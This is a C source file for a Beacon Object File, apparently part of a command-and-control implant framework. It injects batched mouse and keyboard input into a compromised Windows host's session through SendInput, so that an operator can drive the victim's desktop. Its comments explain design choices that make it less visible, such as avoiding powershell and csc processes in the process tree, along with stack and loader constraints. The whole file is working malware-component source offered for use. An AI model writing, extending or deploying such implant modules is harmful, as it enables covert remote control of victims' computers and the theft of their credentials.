/* rdpinput.c — inject a BATCH of pointer and keyboard events, in one call.
 *
 * WHY THIS EXISTS. The RDP viewer used to deliver every single input event as
 * `powershell -NoProfile -c "$sig='[DllImport…]'; Add-Type …; keybd_event(…)"`.
 * That is a process spawn AND a C# compile per keystroke: hundreds of
 * milliseconds of latency, powershell.exe plus csc.exe in the process tree for
 * every click, and a typed password arriving in the wrong order whenever two
 * compiles finished out of sequence. This runs in the implant's own process and
 * hands the whole batch to ONE SendInput call.
 *
 * WINDOWS ONLY, deliberately. rdpview drives an RDP session and RDP targets are
 * Windows; a Linux object would be dead weight carried into every rascal. The
 * Go side refuses other platforms by name rather than falling through — see
 * pkg/bof/rdpinputbof.
 *
 * ARGUMENT FORMAT. One binary blob (BeaconDataExtract), N records of 8 bytes,
 * little-endian:
 *
 *   u8  kind   1 = move, 2 = button, 3 = wheel, 4 = key
 *   u8  arg    kind 2: 0 left 1 middle 2 right, bit 7 set = press
 *              kind 4: 1 = press, 0 = release
 *   u16 code   kind 4: virtual-key code
 *   u16 x      kind 1: absolute X in SCREEN PIXELS | kind 3: wheel delta as i16
 *   u16 y      kind 1: absolute Y in screen pixels
 *
 * COORDINATES ARE PIXELS AND THE BOF NORMALISES THEM. SendInput's absolute mode
 * wants 0..65535, and the first version of this made the CONTROLLER do that
 * conversion — against the viewer's hardcoded 1920x1080. The target is the only
 * side that knows its own screen size, so it asks GetSystemMetrics and converts
 * here; a 2560x1440 host no longer puts every click two thirds of the way to
 * where the operator aimed.
 *
 * A FIXED-WIDTH RECORD rather than one BOF call per event is the whole point:
 * the loader holds a single BOF execution slot per implant (see
 * pkg/bof/inflight.go), so a call per keystroke would serialise the viewer
 * behind itself.
 */
#include "bofdefs.h"

#ifndef _WIN32
#error "rdpinput is a Windows-only BOF; see pkg/bof/rdpinputbof for the refusal"
#endif

WINBOF_IMPORT unsigned int __stdcall USER32$SendInput(unsigned int n, void *inputs, int cb);
WINBOF_IMPORT int __stdcall USER32$SetProcessDPIAware(void);
WINBOF_IMPORT int __stdcall USER32$GetSystemMetrics(int index);

#define SM_CXSCREEN 0
#define SM_CYSCREEN 1

#define INPUT_MOUSE             0
#define INPUT_KEYBOARD          1
#define MOUSEEVENTF_MOVE        0x0001
#define MOUSEEVENTF_ABSOLUTE    0x8000
#define MOUSEEVENTF_LEFTDOWN    0x0002
#define MOUSEEVENTF_LEFTUP      0x0004
#define MOUSEEVENTF_RIGHTDOWN   0x0008
#define MOUSEEVENTF_RIGHTUP     0x0010
#define MOUSEEVENTF_MIDDLEDOWN  0x0020
#define MOUSEEVENTF_MIDDLEUP    0x0040
#define MOUSEEVENTF_WHEEL       0x0800
#define KEYEVENTF_KEYUP         0x0002

/* Win32 structs, laid out to match the x64 ABI exactly. Copied from
   bof-src/vncserver/vnc_windows.c rather than re-derived, so the two BOFs
   cannot disagree about a field offset. */
typedef struct {
    long dx, dy;
    unsigned int mouseData;
    unsigned int dwFlags;
    unsigned int time;
    unsigned long long dwExtraInfo;
} MOUSEINPUT;

typedef struct {
    unsigned short wVk;
    unsigned short wScan;
    unsigned int dwFlags;
    unsigned int time;
    unsigned long long dwExtraInfo;
} KEYBDINPUT;

typedef struct {
    unsigned int type;
    union { MOUSEINPUT mi; KEYBDINPUT ki; } u;
} INPUT;

#define REC_SIZE  8
/* Bounded on purpose, and bounded at SIXTY-FOUR for a measured reason.
 *
 * The array is on the stack, and a length field that came off the wire must not
 * be able to choose how much of it to use. 64 events is already more than one
 * frame interval's worth of input, because the viewer coalesces mouse moves.
 *
 * WHY NOT 128. sizeof(INPUT) is 40, so 128 entries is 5 KB of stack — past the
 * 4 KB page where the compiler inserts a probe call, and the object then carries
 * an undefined ___chkstk_ms. The loader resolves Beacon API names and LIB$Func
 * imports and nothing else, so that is an object that will not load; measured by
 * reading the symbol table before shipping it, and bof-src/vncserver's object
 * has no such symbol either. 64 * 40 = 2560 bytes stays under the threshold and
 * keeps the object free of compiler-runtime dependencies, which is the whole
 * discipline here. */
#define MAX_EVENTS 64

static void bzero_local(void *p, int n) {
    unsigned char *b = (unsigned char *)p;
    while (n-- > 0) *b++ = 0;
}

static unsigned short rd16(const unsigned char *p) {
    return (unsigned short)(p[0] | ((unsigned short)p[1] << 8));
}

void go(char *args, int len) {
    datap parser;
    char *blob;
    int blen = 0, n, i, out = 0;
    INPUT in[MAX_EVENTS];
    const unsigned char *p;
    int sw, sh;

    BeaconDataParse(&parser, args, len);
    blob = BeaconDataExtract(&parser, &blen);
    if (!blob || blen < REC_SIZE) {
        BeaconPrintf(CALLBACK_ERROR,
            "rdpinput: no event blob (got %d bytes, need a multiple of %d)",
            blen, REC_SIZE);
        return;
    }
    /* A trailing partial record is dropped rather than read: the alternative is
       reading past the blob for two bytes of a coordinate. */
    n = blen / REC_SIZE;
    if (n > MAX_EVENTS) n = MAX_EVENTS;

    /* Absolute pointer coordinates are meaningless on a per-monitor-DPI host
       unless the process is DPI aware; without this a click lands short of the
       cursor on any scaled display. */
    USER32$SetProcessDPIAware();
    /* Queried AFTER DPI awareness, or a scaled display reports the scaled size
       and every coordinate is off by the scale factor. */
    sw = USER32$GetSystemMetrics(SM_CXSCREEN);
    sh = USER32$GetSystemMetrics(SM_CYSCREEN);
    if (sw < 2) sw = 2;
    if (sh < 2) sh = 2;

    p = (const unsigned char *)blob;
    for (i = 0; i < n; i++, p += REC_SIZE) {
        unsigned char kind = p[0], arg = p[1];
        unsigned short code = rd16(p + 2);
        unsigned short x = rd16(p + 4), y = rd16(p + 6);

        bzero_local(&in[out], sizeof(INPUT));
        switch (kind) {
        case 1: /* move: pixels in, 0..65535 out */
            in[out].type = INPUT_MOUSE;
            in[out].u.mi.dx = (long)((int)x * 65535 / (sw - 1));
            in[out].u.mi.dy = (long)((int)y * 65535 / (sh - 1));
            in[out].u.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE;
            out++;
            break;
        case 2: { /* button */
            unsigned int f = 0;
            int press = (arg & 0x80) != 0;
            switch (arg & 0x7f) {
            case 0: f = press ? MOUSEEVENTF_LEFTDOWN : MOUSEEVENTF_LEFTUP; break;
            case 1: f = press ? MOUSEEVENTF_MIDDLEDOWN : MOUSEEVENTF_MIDDLEUP; break;
            case 2: f = press ? MOUSEEVENTF_RIGHTDOWN : MOUSEEVENTF_RIGHTUP; break;
            default: break;
            }
            if (!f) break;              /* unknown button: skipped, not guessed */
            in[out].type = INPUT_MOUSE;
            in[out].u.mi.dwFlags = f;
            out++;
            break;
        }
        case 3: /* wheel */
            in[out].type = INPUT_MOUSE;
            in[out].u.mi.mouseData = (unsigned int)(int)(short)x;
            in[out].u.mi.dwFlags = MOUSEEVENTF_WHEEL;
            out++;
            break;
        case 4: /* key */
            if (!code) break;           /* no virtual key: skipped */
            in[out].type = INPUT_KEYBOARD;
            in[out].u.ki.wVk = code;
            in[out].u.ki.dwFlags = arg ? 0 : KEYEVENTF_KEYUP;
            out++;
            break;
        default:
            break;                      /* unknown kind: skipped */
        }
    }

    if (out == 0) {
        BeaconPrintf(CALLBACK_ERROR, "rdpinput: %d record(s), none recognised", n);
        return;
    }
    /* ONE call for the whole batch. SendInput is documented to insert the array
       atomically with respect to other threads' input, which is also what keeps
       a shift-down / key / shift-up triple from being interleaved. */
    unsigned int sent = USER32$SendInput((unsigned int)out, in, (int)sizeof(INPUT));
    if (sent != (unsigned int)out) {
        /* Partial injection is reported rather than ignored: it means the input
           desktop rejected events, which is what a locked session looks like. */
        BeaconPrintf(CALLBACK_ERROR,
            "rdpinput: SendInput accepted %u of %d event(s) — is the session locked "
            "or on another desktop?", sent, out);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "rdpinput: %d event(s)", out);
}
